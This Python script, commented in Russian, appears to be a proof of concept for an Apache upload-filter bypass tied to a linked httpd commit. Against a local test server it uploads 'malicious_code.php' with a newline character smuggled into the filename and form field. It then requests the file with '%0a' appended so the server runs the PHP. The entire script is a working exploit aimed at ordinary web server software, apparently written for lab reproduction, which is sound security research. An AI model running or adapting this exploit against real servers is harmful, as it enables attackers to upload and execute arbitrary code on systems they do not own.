import requests

url = "http://localhost:8080/"

with open('malicious_code.php', 'rb') as f:
    print("\n\n/====== PHP код с корректным расширением =====/")

    files = {
        'file': ('malicious_code.php', f, 'text/plain')
    }

    data = {
        'name': 'malicious_code.php'
    }

    response = requests.post(url, files=files, data=data)
    print("Status Code:", response.status_code)
    print("Response:", response.text)


with open('malicious_code.php', 'rb') as f:
    print("\n\n/====== PHP код с символом НОВОЙ СТРОКИ в названии расширения ======/")

    files = {
        'file': ('malicious_code.php\x0a', f, 'text/plain')
    }

    data = {
        'name': 'malicious_code.php\x0a'
    }

    response = requests.post(url, files=files, data=data)
    print("Status Code:", response.status_code)
    print("Response:", response.text)


url = "http://localhost:8080/malicious_code.php%0a"

print("\n\n/====== Получение загруженного файла ======/ ")
response = requests.get(url)
print("-- Status Code:", response.status_code)
print('-- Response:\n', response.text)




# import os
#
# # Создаем файл с символом новой строки
# filename = 'malicious_code.php\x0a'
# with open(filename, 'w') as f:
#     f.write('Some malicious code')
#
# print(f"File created: {repr(filename)}")
#
# # Проверяем что файл создался
# files = os.listdir('.')
# print("Files in directory:")
# for f in files:
#     print(repr(f))

# https://github.com/apache/httpd/commit/4d766e70501cd1150aa53dd4b0b1b362f3529e84